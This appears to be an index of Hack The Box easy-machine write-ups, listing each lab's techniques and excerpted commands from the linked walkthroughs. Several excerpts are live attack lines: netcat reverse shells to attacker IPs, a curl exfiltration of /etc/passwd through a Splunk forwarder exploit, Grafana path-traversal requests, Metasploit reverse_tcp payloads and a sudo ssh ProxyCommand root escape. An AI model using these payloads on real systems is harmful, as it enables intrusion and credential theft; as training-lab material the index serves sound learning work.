  - `## Discovering cronjob, writing Python shellcode via XSLT injection & gaining initial foothold`
  - `Once inside, we crack a weak password and discover a binary with sudo privileges. We forge it’s config file for Perl shell script and gain Root shell.`
  - `## Nmap scan`

## CozyHosting
- Source : `achines/easy/README.md` — https://cyberarri.com/2025/01/04/cozyhosting-htb-writeup/
- Techniques indexées : Leak session cookie from Spring Boot Actuator endpoints, command injection in SSH hostname field, crack PostgreSQL hash, sudo ssh for root
  - `sudo nmap -Pn -p- <IP> -oN nmap.cozyhosting -T4 --min-rate=2000 -A`
  - `This revealed a hash for the “admin” user that I then copied to a local file that I named “hash.txt”. From here, I cracked the hash using the command:`
  - `john --wordlist=/opt/Tools/rockyou.txt hash.txt`
  - `sudo /usr/bin/ssh -o ProxyCommand=';sh 0<&2 1>&2' x`
  - `A few things I enjoy are a good Burp, some Worms with Phishing, and good Cupps to enjoy with John and Hydra. Let’s be Social to Connect. Rock You!! 🙂`
  - `The write-up details accessing a retired Hack The Box machine using techniques like NMAP and various web enumeration tools to obtain root access.`
  - `My first step was to perform an NMAP scan on the target machine using the given IP address. The scan I used was:`
  - `” to run various other scans like simple scripts, OS scan, check service versions, and more. Below is a picture of the NMAP results.`

## CozyHosting
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=okTl6kWrncg
- Techniques indexées : Leak session cookie from Spring Boot Actuator endpoints, command injection in SSH hostname field, crack PostgreSQL hash, sudo ssh for root

## Cronos
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/linux-boxes/cronos-writeup-w-o-metasploit
- Techniques indexées : Zone transfer reveals admin subdomain, SQLi bypass login, command injection, cron privesc
  - `Regardless, if you want to perform the attack using sqlmap, first intercept the request using Burp and save it in a file (login.txt). Then, run sqlmap on the request.`
  - `from online. After I tried a few, the following payload in the username field successfully exploited the SQL injection vulnerability.`
  - `I used the verbosity level 4 so that I can see the payload sqlmap uses for each request.`
  - `For the above payload we get a redirect to the welcome page. To test it out, go back to the browser and enter the payload in the username field. Then hit submit.`
  - `An SQL injection that allowed us to bypass authentication. To prevent this vulnerability from occurring, there are`
  - `First thing first, we run a quick initial nmap scan to see which ports are open and which services are running on those ports.`
  - `: run default nmap scripts`
  - `nmap/initial`

## Cronos
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-cronos-walkthrough/
- Techniques indexées : Zone transfer reveals admin subdomain, SQLi bypass login, command injection, cron privesc
  - `msf exploit(multi/script/web_delivery) set payload php/meterpreter/reverse_tcp`
  - `msf exploit(multi/script/web_delivery) exploit`
  - `so let’s begin with nmap port enumeration.`
  - `nmap -A <IP>`
  - `Now in this critical situation, we thought of running command injection;`
  - `We have used Metasploit exploit`
  - `msf use exploit/multi/script/web_delivery`
  - `msf exploit(multi/script/web_delivery) set target 1`

## Cronos
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=CYeVUmOar3I
- Techniques indexées : Zone transfer reveals admin subdomain, SQLi bypass login, command injection, cron privesc

## Curling
- Source : `achines/easy/README.md` — https://0xrick.github.io/hack-the-box/curling/
- Techniques indexées : Find base64 password in page source for Joomla admin, edit template for shell, cron privesc
  - `As always we will start with nmap to scan for open ports and services :`
  - `nmap -sV -sT -sC curling.htb`
  - `We only get 2 open ports , 80 running http and 22 running ssh. Let’s look at http.`
  - `And it worked. While I was doing this enumeration I ran gobuster in the background and got these results :`
  - `'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.xx.xx 1337 >/tmp/f'`
  - `shell. So I tried for a long time to bypass the`
  - `CVE-2019-7304`
  - `I got the exploit from`

## Curling
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-curling-walkthrough/
- Techniques indexées : Find base64 password in page source for Joomla admin, edit template for shell, cron privesc
  - `msf exploit(multi/handler) > set payload php/meterpreter/reverse_tcp`
  - `Network scanning (Nmap)`
  - `Creating Payload using msfvenom`
  - `Getting SSH Session`
  - `Let’s start off with our basic Nmap command to find out the open ports and services.`
  - `nmap -sV -sC -T4 -p- <IP>`
  - `The Nmap scan shows 2 open ports:`
  - `22(SSH), 80(HTTP)`

## Curling
- Source : `achines/easy/README.md` — https://snowscan.io/htb-writeup-curling/
- Techniques indexées : Find base64 password in page source for Joomla admin, edit template for shell, cron privesc
  - `running in a root cronjob. We can change the config file so that cURL gets our SSH public key and saves it into the root ssh directory`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-27 16:22 EDT`
  - `First, let’s upload our ssh key so we don’t have to rely on that meterpreter shell:`
  - `floris@curling:~$ echo "ssh-rsa AAAAB...DhscPOtelvd root@ragingunicorn" > .ssh/authorized_keys`
  - `root@ragingunicorn:~/hackthebox/Machines# nmap -sV -sV curling.htb`
  - `Nmap scan report for curling.htb (<IP>)`
  - `22/tcp open ssh OpenSSH 7.6p1 Ubuntu 4 (Ubuntu Linux; protocol 2.0)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Data
- Source : `achines/easy/README.md` — https://panosoikogr.github.io/2025/10/22/HTB-Data/
- Techniques indexées : Exploit Grafana 8.x unauth path traversal to read SQLite DB, crack bcrypt hash with hashcat, abuse sudo `docker exec` to mount host filesystem for root
  - `We can exploit this vulnerability using the following path traversal technique to read`
  - `python3 grafana2hashcat.py hash`
  - `The tool returns the hash in SHA-256 format, which is compatible with Hashcat.`
  - `Now we can crack the hash using Hashcat with the rockyou.txt wordlist:`
  - `sudo docker exec -it --user root e6ff5b1cbc85cdb2157879161e42a08c1062da655f5a6b7e24488342339d4b81 bash`
  - `- Exploiting Docker sudo permissions to gain root`
  - `Grafana Local File Inclusion (LFI)`
  - `, credential extraction, hash cracking with`

## Data
- Source : `achines/easy/README.md` — https://behindsecurity.com/posts/htb-data-ctf/
- Techniques indexées : Exploit Grafana 8.x unauth path traversal to read SQLite DB, crack bcrypt hash with hashcat, abuse sudo `docker exec` to mount host filesystem for root
  - `The resulting hash file format places the hash and salt on a single line, separated by a comma:`
  - `: Allowing unrestricted docker exec as root with NOPASSWD is extremely dangerous. Sudo permissions should follow the principle of least privilege with specific, limited commands.`
  - `Docker Container Breakout Techniques: https://juggernaut-sec.com/docker-breakout-lpe/`
  - `Exploiting the Path Traversal`
  - `curl http://data.vl:3000/public/plugins/mysql/..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd`
  - `I retrieved the database file using the same path traversal technique:`
  - `curl http://data.vl:3000/public/plugins/mysql/..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Fvar%2Flib%2Fgrafana%2Fgrafana.db`
  - `Hash Format Conversion`

## Devel
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/windows-boxes/devel-writeup-w-o-metasploit
- Techniques indexées : Upload ASPX webshell via anonymous FTP to IIS webroot, kernel exploit for SYSTEM
  - `Then, we’ll upload the generated payload on the FTP server and confirm that it has been uploaded.`
  - `Alright, we have a compiled exploit. Now what is left is to transfer the exploit to the target (Devel) machine.`
  - `First thing first, we run a quick initial nmap scan to see which ports are open and which services are running on those ports.`
  - `: run default nmap scripts`
  - `nmap/initial`
  - `Before we start investigating the open ports, let’s run more comprehensive nmap scans in the background to make sure we cover all bases.`
  - `Let’s run an nmap scan that covers all ports.`
  - `Similarly, we run an nmap scan with the`

## Devel
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-devel-walkthrough/
- Techniques indexées : Upload ASPX webshell via anonymous FTP to IIS webroot, kernel exploit for SYSTEM
  - `msf exploit(multi/handler) set payload windows/meterpreter/reverse_tcp`
  - `msf exploit(multi/handler) exploit`
  - `Exploit Suggester truly proof itself by suggesting another exploit name to which target is vulnerable. So now we will go with the last option as highlighted in the image.`
  - `msf exploit(ms10_015_kitrap0d) >exploit`
  - `so let’s initiate with nmap port enumeration.`
  - `nmap -A <IP>`
  - `Gaining Initial Foothold via File Upload`
  - `msf use exploit/multi/handler`

## Devel
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=2LNyAbroZUk
- Techniques indexées : Upload ASPX webshell via anonymous FTP to IIS webroot, kernel exploit for SYSTEM

## Devvortex
- Source : `achines/easy/README.md` — https://dev.to/mrtnsgs/hackthebox-writeup-devvortex-retired-1d42
- Techniques indexées : Exploit Joomla CVE-2023-23752 to leak DB creds, access admin panel, template RCE for shell, apport-cli (CVE-2023-1326) for root
  - `CVE-2023-1326`
  - `Iremos iniciar realizando uma varredura no host alvo a procura de portas abertas, para isso vamos utilizar o nmap:`
  - `Starting Nmap 7.93`
  - `Nmap scan report`
  - `22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.9`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/`
  - `ID Response Lines Word Chars Payload`
  - `O mesmo parece ser similar ao domínio principal. A fim de buscar mais informações iremos realizar uma enumeração de diretórios e endpoints utilizando desta vez o gobuster:`

## Devvortex
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=jdWOXokQQK0
- Techniques indexées : Exploit Joomla CVE-2023-23752 to leak DB creds, access admin panel, template RCE for shell, apport-cli (CVE-2023-1326) for root

## Devvortex Writeup Hack The box (Rian Friedt)
- Source : `achines/easy/README.md` — https://rianfriedt.medium.com/devvortex-writeup-hack-the-box-rian-friedt-a46ae2ab7886
- Techniques indexées : Exploit Joomla CVE-2023-23752 to leak DB creds, access admin panel, template RCE for shell, apport-cli (CVE-2023-1326) for root
  - `sudo nmap <IP> -p 22,80 -A`
  - `hashcat -a 0 -m 3200 hash /usr/share/wordlists/rockyou.txt — show`
  - `the exploit doesnt work at the first try lets try to fix it`
  - `got the hash`
  - `lets go for the ssh`
  - `now to the Privesc`

## Doctor
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/doctor-hackthebox-walkthrough/
- Techniques indexées : Server-Side Template Injection in Flask app for command execution, Splunk Universal Forwarder RCE for root
  - `python3 PySplunkWhisperer2_remote.py --host <IP> --lhost 10.10.XX.XX --username shaun --password PASSWORD --payload "curl -F 'data=@/etc/passwd' http://10.10.XX.XX:6666`
  - `python3 PySplunkWhisperer2_remote.py --host <IP> --lhost 10.10.XX.XX --username shaun --password PASSWORD --payload "nc.traditional -e /bin/sh 10.10.XX.XX 6666"`
  - `SSTI Vulnerability to RCE`
  - `nmap -A -p- <IP>`
  - `We will send a message to we python server with text file, as proof of concept.`
  - `<img src=http://10.10.XX.XX/$(nc.traditional$IFS-e$IFS/bin/bash$IFS’10.10.XX.XX’$IFS’5555′)>`
  - `We repeat the process, this occasion we use a payload for a`

## Doctor
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=JcOR9krOPFY
- Techniques indexées : Server-Side Template Injection in Flask app for command execution, Splunk Universal Forwarder RCE for root

## Doctor
- Source : `achines/easy/README.md` — https://chr0x6eos.github.io/2021/02/06/htb-Doctor.html
- Techniques indexées : Server-Side Template Injection in Flask app for command execution, Splunk Universal Forwarder RCE for root
  - `Seems like the target is not vulnerable to Template injection. Let us further enumerate the webpage with a gobuster to find more endpoints to enumerate.`
  - `Let us continue our SSTI enumeration, by testing the final payload:`
  - `Seems like we did cause some error on the server with this payload. Let us try a Jinja2 payload next:`
  - `Let us try following Jinja2 payload for RCE:`
  - `python exploit script`
  - `to exploit the SSTI (available on my`
  - `The exploit uploads the malicious app and executes our payload.`
  - `We begin our enumeration with a nmap scan for open ports.`

## Dog
- Source : `achines/easy/README.md` — https://blog.bravosec.net/posts/HackTheBox-Writeup-Dog/
- Techniques indexées : Discover exposed .git with credentials, credential stuffing into Backdrop CMS, authenticated RCE via module upload, sudo bee eval for root
  - `# Nmap 7.95 scan initiated Sun Mar 9 19:32:59 2025 as: /usr/lib/nmap/nmap -sVC --version-all -T4 -Pn -vv -oA ./nmap/full_tcp_scan -p 22,80, <IP>`
  - `git-dumper http://<IP>/ git-dumper`
  - `The repository wasn’t cloned from a git repo, it was likely downloaded from official releases and initialized to a local git repository with only 1 commit`
  - `enum-version`
  - `Dog is an easy-rated Linux machine that involves reading sensitive information through an exposed git repository and exposing credentials to get administrator access to`
  - `. The admin privileges allow an attacker to exploit Remote Code Execution by uploading a malicious archive containing a`
  - `Nmap scan report`
  - `22/tcp open ssh syn-ack ttl 63 OpenSSH 8.2p1 Ubuntu 4ubuntu0.12`

## Driver
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=lQ5eVUsQoKk
- Techniques indexées : Upload SCF file to printer share capturing NTLM hash, crack hash for WinRM, PrintNightmare (CVE-2021-1675) for SYSTEM

## Editor Writeup (HackTheBox Easy Machine)
- Source : `achines/easy/README.md` — https://medium.com/@ivandano77/editor-writeup-hackthebox-easy-machine-c3b457f7f3ef
- Techniques indexées : Discover Gitea repository with exposed credentials, SSH access, exploit sudo misconfiguration for root
  - `CVE-2025-24893 - XWiki Groovy RCE Exploit`
  - `Starting Nmap 7.95 ( https://nmap.org ) at 2025-09-05 16:28 CEST`
  - `When I researched this XWiki version, I found an unauthenticated RCE vulnerability and this Github repo with PoC exploit.`
  - `└─$ gcc -o nvme exploit.c`
  - `## Nmap scan`
  - `Starting with the Nmap scan.`
  - `└─# nmap -A <IP> -T5`
  - `Nmap scan report for <IP>`

## Editorial
- Source : `achines/easy/README.md` — https://b0rgch3n.github.io/2024/09/03/writeup-hackthebox-editorial/
- Techniques indexées : Exploit SSRF in cover upload to access internal API, find credentials in Git repository history, CVE-2022-24439 GitPython RCE with sudo for root
  - `As you know, the SSH service on port 22 is never the first choice.`
  - `and the one on the top right is for selecting the file to upload.`
  - `burpsuite: testing ssrf`
  - `Nmap Top1k List`
  - `Use these credentials to log in to the SSH service.`
  - `#!/usr/bin/python3`
  - `CVE-2022-24439`
  - `CVE-2022-25912`

## Eloquia
- Source : `achines/easy/README.md` — https://manesec.github.io/2025/12/17/2025/79-hackthebox-Eloquia/
- Techniques indexées : Microservice (Eureka discovery) OAuth callback lacks state parameter, CSRF the admin into linking attacker's Qooqle account to admin Eloquia profile for admin login

## EscapeTwo
- Source : `achines/easy/README.md` — https://emp3r0r10.github.io/hackthebox/EscapeTwo-Walkthrough/
- Techniques indexées : Extract creds from corrupted Excel file on share, password spray, MSSQL access, ADCS ESC1 certificate abuse for admin
  - `nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm=<Domain>,userdb=<Wordlist> <IP>`
  - `nmap -p 139,445 --script smb-enum-shares, smb-enum-users <IP>`
  - `Kerberoasting is a post-exploitation attack technique that attempts to obtain a password hash of an Active Directory account that has a Service Principal Name (“SPN”).`
  - `Command: ` python GetUserSPNs.py`
  - `ldapsearch -x -H ldap://<IP> -x -s base`
  - `nmap -Pn -n -sV --script "ldap* and not brute" -p 389,3268,3269,636 $IP`
  - `smbclient -L //$IP -N`
  - `nmap -p 1433 -sV <IP>`

## Expressway Writeup (HackTheBox Easy Machine)
- Source : `achines/easy/README.md` — https://medium.com/@ivandano77/expressway-writeup-hackthebox-easy-machine-edb56665e955
- Techniques indexées : Enumerate IKE service on UDP 500, obtain and crack PSK hash for SSH, exploit vulnerable sudo version for root
  - `The Nmap scan showed 1 open port. Port 22 for SSH. Immediately, it struck me as weird to have only SSH active on the machine, let’s perform more enumeration.`
  - `We start with classic port scan and discover IKE service on UDP port 500. During enumeration of this service, we get the PSK hash. We crack it and use it to login via SSH.`
  - `Once inside, we identify an old sudo version and find out that it’s vulnerable. We exploit the weakness and get the Root shell and full access.`
  - `Starting Nmap 7.95 ( https://nmap.org ) at 2025-10-17 18:17 CEST`
  - `Starting Nmap 7.95 ( https://nmap.org ) at 2025-10-17 18:34 CEST`
  - `Just like any hash, we can try to crack it using our favourite cracking tools. I used Hashcat for GPU-accelerated cracking, which was successful.`
  - `Hashcat cracked the PSK hash`
  - `ike@expressway:/tmp$ wget http://<IP>:9000/exploit.sh`

## Facts
- Source : `achines/easy/README.md` — https://www.ibrahimisiaqbolaji.com/2026/02/facts-hack-box-walkthrough.html
- Techniques indexées : Register low-priv user, exploit IDOR in profile update to grant admin role, path traversal to read SSH key, sudo `facter --custom-dir` Ruby execution for root

## Fluffy Writeup (HackTheBox Easy Machine)
- Source : `achines/easy/README.md` — https://medium.com/@ivandano77/fluffy-writeup-hackthebox-easy-machine-f5d460be3312
- Techniques indexées : Assumed breach: exploit CVE-2025-24071 NTLMv2 leak for user pivot, abuse AD Certificate Services ESC16 for Administrator
  - `└─$ sudo nmap -Pn -A -p 53,88,139,445,464,389,636,593,5985,3268,3269 <IP> -T5`
  - `Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-25 11:33 EDT`
  - `## Enumerating SMB shares, discovering critical vulnerability & capturing NTLMv2 hash for user “p.agila” with Responder`
  - `└─$ python3 exploit.py`
  - `putting file exploit.zip as \exploit.zip (3.2 kb/s) (average 3.1 kb/s)`
  - `Now, all we have to do is wait for someone who unzips the file. After a while, user named “p.agila” unzips our malicious archive and his NTLMv2 hash appears in our Responder.`
  - `captured NTLMv2 hash of user “p.agila” by Responder`
  - `Great! Now we can try to crack the hash with tool like Hashcat. And that was a success.`

## FriendZone
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/linux-boxes/friendzone-writeup-w-o-metasploit
- Techniques indexées : Zone transfer reveals vhosts, find creds in SMB, LFI to RCE via uploaded PHP, writable cron module for root
  - `First thing first, we run a quick initial nmap scan to see which ports are open and which services are running on those ports.`
  - `: run default nmap scripts`
  - `Before we start investigating these ports, let’s run more comprehensive nmap scans in the background to make sure we cover all bases.`
  - `Let’s run an nmap scan that covers all ports.`
  - `Similarly, we run an nmap scan with the`
  - `Before we move on to enumeration, let’s make a few mental notes about the nmap scan results.`
  - `Similar to FTP, there isn’t many critical exploits associated with the version of SSH that is being used, so we’ll need credentials for this service as well.`
  - `Nope. Next, run gobuster to enumerate directories.`

## FriendZone
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-friendzone-walkthrough/
- Techniques indexées : Zone transfer reveals vhosts, find creds in SMB, LFI to RCE via uploaded PHP, writable cron module for root
  - `Taking privilege of python library, we can create a bogus python library named as os.py to call root flag through this file.`
  - `Abusing Python Library`
  - `Let’s start off with scanning with the nmap to check open ports.`
  - `nmap -sC -sV <IP>`
  - `From nmap scan we found so many ports are opened such as 22,53,80,443, 445 and several services were available and we noted the SSL certificate is registered as friendzone.red.`
  - `and this could be a clue for proceeding further. As per nmap scan result, port 53 is open for TCP which means there may be some possibilities for DNS Zone Transfer.`
  - `Exploiting LFI`
  - `smbclient //<IP>/Development`

## FriendZone
- Source : `achines/easy/README.md` — https://0xrick.github.io/hack-the-box/friendzone/
- Techniques indexées : Zone transfer reveals vhosts, find creds in SMB, LFI to RCE via uploaded PHP, writable cron module for root
  - `nmap -sV -sT friendzone.htb`
  - `root@kali:~/Desktop/HTB/boxes/friendzone# smbclient --list friendzone.htb -U ""`
  - `root@kali:~/Desktop/HTB/boxes/friendzone# smbclient //friendzone.htb/general -U ""`
  - `root@kali:~/Desktop/HTB/boxes/friendzone# smbclient //friendzone.htb/development -U ""`
  - `LFI in dashboard.php, User Flag`
  - `then include that file. We can upload files to the`
  - `'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.xx.xx 1337 >/tmp/f'`
  - `SSH as friend, Privilege Escalation`

## FriendZone
- Source : `achines/easy/README.md` — https://snowscan.io/htb-writeup-friendzone/
- Techniques indexées : Zone transfer reveals vhosts, find creds in SMB, LFI to RCE via uploaded PHP, writable cron module for root
  - `The dashboard page contains an LFI which I can use in combination with the writable SMB share to get RCE`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-09 19:05 EST`
  - `# nmap -p 445 --script=smb-enum-shares <IP>`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-09 20:52 EST`
  - `, but none of the files I tried to upload from the previous upload page are found in that directory.`
  - `share I saw earlier is writable by the guest user so I can upload a PHP reverse shell in there and use the LFI to trigger it. The full path of the share is`
  - `A python script using`
  - `# nmap -sC -sV -p- <IP>`

## GoodGames
- Source : `achines/easy/README.md` — https://threatninja.net/hack-the-box-goodgames-machine-walkthrough-easy-difficulty/
- Techniques indexées : SQL injection in login to dump admin hash, SSTI in Flask dashboard for shell in container, mount host filesystem for root
  - `We obtain a password hash and let’s crack the hash using hashcat`
  - `As for the root flag, you need to abuse a docker escape and copy the /bin/bash into Augustus access and give the root permission inside the docker environment`
  - `SSTI in Flask/Jinja2. What is SSTI ( Server-Side Template… | by IndominusByte | Medium`
  - `A Simple Flask (Jinja2) Server-Side Template Injection (SSTI) Example (kleiber.me)`
  - `For the user flag, you will need to run some SQLi Attacks on the login page. After that, we also need to abuse the SSTI on my profile page.`
  - `nmap -sC -sV -p- <IP Address> -PN`
  - `Let’s enumerate the website by using gobuster while accessing the website dashboard`
  - `Nice! We managed to see the dashboard but there are no vulnerabilities or places to exploit at the website dashboard.`

## GoodGames
- Source : `achines/easy/README.md` — https://erichogue.ca/2022/04/HTB/GoodGames
- Techniques indexées : SQL injection in login to dump admin hash, SSTI in Flask dashboard for shell in container, mount host filesystem for root
  - `. Being the only post that lead somewhere, I was sure the exploit was in there. But I couldn’t exploit it.`
  - `I had the MD5 hash of the admin password. I launched hashcat to crack it.`
  - `Then I used curl in the container to download nmap.`
  - `root@3a453ab39d3d:/tmp# curl <IP>:8000/nmap`
  - `I had the first flag, and a username. I tried SSH with that new username and the passwords I had found. The admin password I found with the SQL Injection worked.`
  - `"nmap -vvv -p "`
  - `After a while, I went back to the login page and tried SQL Injection.`
  - `I tried the simplest injection “’ or 1 = 1 – -“ and it worked on the first attempt.`

## GoodGames
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/goodgames-hackthebox-walkthrough/
- Techniques indexées : SQL injection in login to dump admin hash, SSTI in Flask dashboard for shell in container, mount host filesystem for root
  - `SQL Injection Exploitation with sqlmap`
  - `Server-Side Template Injection (SSTI) Exploitation`
  - `We are capturing login request on burp to check if there is any SQL injection vulnerability present in the target system. We captured the request and saved as`
  - `on sqlmap which will be going to find out the database name if the web application login parameter is vulnerable to SQL injection. Full functions of the flags are given below.`
  - `A server-side template injection (SSTI) vulnerability`
  - `wget https://github.com/andrew-d/static-binaries/blob/master/binaries/linux/x86_64/nmap`
  - `wget <IP>/nmap`
  - `From the nmap scan, we found that 2 ports are open where 22 port is running SSH service and port 80 is running HTTP service.`

## Grandpa
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-grandpa-walkthrough/
- Techniques indexées : Exploit IIS WebDAV buffer overflow, token impersonation (churrasco) for SYSTEM
  - `and found a Remote Buffer overflow vulnerability in Microsoft`
  - `msf exploit(windows/iis/iis_webdav_scstoragepathfromurl) set payload windows/meterpreter/reverse_tcp`
  - `Exploit Suggester truly proof itself by suggesting another exploit name to which target is vulnerable. So now we will go with the last option as highlighted in the image.`
  - `so let’s begin with nmap port enumeration.`
  - `nmap -p- -sV <IP>`
  - `From nmap result I found the following information.`
  - `you can check this exploit in google also.`
  - `command in the terminal and load Metasploit framework for using Microsoft IIS WebDAV ScStoragePathFromUrl Overflow module for exploiting target machine.`

## Grandpa
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/windows-boxes/grandpa-writeup-w-metasploit
- Techniques indexées : Exploit IIS WebDAV buffer overflow, token impersonation (churrasco) for SYSTEM
  - `Microsoft IIS 6.0 is vulnerable to a remote buffer overflow.`
  - `Look into the directories/files that gobuster found. We don’t find anything useful. Next, let’s test the allowed HTTP methods.`
  - `Viewing the exploit on`
  - `. Let’s see if Metasploit has an exploit for it.`
  - `It does. Let’s switch to that exploit and configure the RHOST to the Grandpa IP address.`
  - `Then run the exploit.`
  - `We’ll use the Local Exploit Suggester module to check the box for local vulnerabilities.`
  - `Run the Local Exploit Suggester.`

## Granny
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-granny-walkthrough/
- Techniques indexées : Upload webshell via WebDAV PUT method, token impersonation for SYSTEM
  - `Exploit Suggester truly proof itself by suggesting another exploit name to which target is vulnerable. So now we will go with the last option as highlighted in the image.`
  - `msf exploit(windows/local/ppr_flatten_rec) > exploit`
  - `so let’s initiate with nmap port enumeration.`
  - `nmap -A <IP>`
  - `Since we know Microsoft IIS httpd 6.0 is running in victims system therefore when I Google I found Rapid 7 exploit for this as highlighted in given below image.`
  - `use exploit/windows/iis/iis_webdav_upload_asp`
  - `msf exploit(windows/iis/iis_webdav_upload_asp) >set rhost <IP>`
  - `msf exploit(windows/iis/iis_webdav_upload_asp) >run`

## Granny
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/windows-boxes/granny-writeup-w-o-and-w-metasploit
- Techniques indexées : Upload webshell via WebDAV PUT method, token impersonation for SYSTEM
  - `Then upload the shell payload in the same way we did before.`
  - `Look into the directories/files that gobuster found. We don’t find anything useful. Next, let’s test the allowed HTTP methods.`
  - `Perfect! Now we have confirmed that we can successfully upload and execute ASPX code on the web server.`
  - `: where to save the payload`
  - `so that we can upload it on the server.`
  - `Then upload the file on the web server and change the file extension to ASPX.`
  - `Windows Exploit Suggester`
  - `Microsoft Windows Server 2003 — Token Kidnapping Local Privilege Escalation`

## GreenHorn
- Source : `achines/easy/README.md` — https://www.hackthebox.com/machines/greenhorn
- Techniques indexées : Crack SHA-512 hash from Gitea, exploit Pluck CVE-2023-50564 ZIP upload RCE, recover pixelated password from PDF using Depix for root
  - `Ready. Set. PWN!`

## Hack The Box [13] : Codify-Writeup
- Source : `achines/easy/README.md` — https://medium.com/@onurinalkac/hack-the-box-codify-writeup-41af71f1b78f
- Techniques indexées : Exploit vm2 CVE-2023-32314 sandbox escape for RCE, find SQLite DB with bcrypt hash, exploit bcrypt comparison bug in bash for root
  - `**>>>**[**https://github.com/rvizx/VM2-Exploit**](https://github.com/rvizx/VM2-Exploit)`
  - `vm2 rce payload`
  - `We need to crack this hash by using Hashcat.`
  - `NOTE: We can also use John to crack Joshua’s hash.`
  - `* **USER_PASS** is set to the list of filenames: **examplehashes exp.sh expedited.sh exploit fuzzing joshuahash.txt nmap tickets.db**.`
  - `* The script prints “Entered: examplehashes expedited.sh exp.sh exploit fuzzing joshuahash.txt nmap tickets.db”.`
  - `**nmap -sV -sC -p- --open -vvv -T4 <TargetIP> -oA CODIFYmapOutputs**`
  - `We understand that vm2 is vulnerable to RCE.`

## Hack The Box [14] : Nibbles-Writeup
- Source : `achines/easy/README.md` — https://medium.com/@onurinalkac/hack-the-box-nibbles-writeup-ff24ab7b502e
- Techniques indexées : Guess admin credentials on NibbleBlog, upload PHP shell via My Image plugin, sudo for root
  - `It is not useful for us since we want to upload a shell file to the server. So, let’s try to upload a reverse shell file to a directory on the target machine.`
  - `**>>>**[**https://packetstormsecurity.com/files/133425/NibbleBlog-4.0.3-Shell-Upload.html**](https://packetstormsecurity.com/files/133425/NibbleBlog-4.0.3-Shell-Upload.html)`
  - `**nmap -sV -sC -p- --open -vvv -T4 <TargetIP> -oA NIBBLESmapOutputs**`
  - `**nmap --script vuln -p 22,80 -vvv -T4 <TargetIP> -oA NIBBLESVulnScan**`
  - `**nikto -h http://nibbles.htb/nibbleblog**`
  - `From the outputs of nikto and dirb, we can move on these pages.`
  - `Now, we see that the file upload vulnerability exists for Nibbleblog version 4.0.3.`
  - `PoC of the file upload vulnerability`

## Hack The Box [1] : Two Million -Writeup
- Source : `achines/easy/README.md` — https://medium.com/@onurinalkac/hack-the-box-two-million-writeup-c7f839e076f6
- Techniques indexées : Reverse invite code API, register account, IDOR to make admin, command injection in VPN generate, OverlayFS CVE-2023-0386 for root
  - `curl -s -q 2million.htb/api/v1 -H 'Cookie: PHPSESSID=0tl2fc7c8kcrn43u6vk7ll9tvh' | jq .`
  - `**>>>**[**https://github.com/xkaneiki/CVE-2023-0386**](https://github.com/xkaneiki/CVE-2023-0386)`
  - `GCC does exist on the vulnerable machine. So we can use this exploit.`
  - `**wget http://<HTBOXVPNIP>:80/CVE-2023-0386.tar.bz2**`
  - `>>> Add machine’s IP to /etc/hosts (IP 2million.htb) (In the nmap result we see that “redirect to **http://2million.htb**”)`
  - `**nmap -sV -sC -p- -vvv -T4 <TargetIP> -oA 2millionNmapOutput**`
  - `**nmap - script vuln -vvv -T4 <TargetIP> -p 22,80 -oA 2millionVulnNmapOutput**`
  - `We get nothing useful informations from the nmap scripts. Thus we keep searching some tips on 2million.htb`

## Hack The Box [2] : Optimum — Writeup
- Source : `achines/easy/README.md` — https://medium.com/@onurinalkac/hack-the-box-optimum-writeup-78ef32f409c4
- Techniques indexées : Exploit HttpFileServer RCE for user shell, MS16-032 for SYSTEM
  - `Rejetto HttpFileServer 2.3.x RCE Exploit`
  - `We can verify if the target system is vulnerable to RCE by attempting to exploit the identified vulnerability.`
  - `**>>>**[**https://www.exploit-db.com/exploits/39161**](https://www.exploit-db.com/exploits/39161)`
  - `**>>>**[**https://www.exploit-db.com/exploits/49584**](https://www.exploit-db.com/exploits/49584)`
  - `**nmap -sV -sC -p- -vvv -T4 <TARGETIP> -oA OPTIMUMNmapOutput**`
  - `After the nmap enumeration, we first look at the page[**http://optimum.htb**](http://optimum.htb/)`
  - `After that, we immediately search for exploits related to HFS 2.3 on Google. Following a quick search, we discovered that HFS is vulnerable to Remote Code Execution (RCE).`
  - `First, we try this exploit:`

## Hack The Box [7] : Shocker -Writeup
- Source : `achines/easy/README.md` — https://medium.com/@onurinalkac/hack-the-box-shocker-writeup-94e3c6ab6c7e
- Techniques indexées : Exploit Shellshock in CGI script for user shell, sudo perl for root
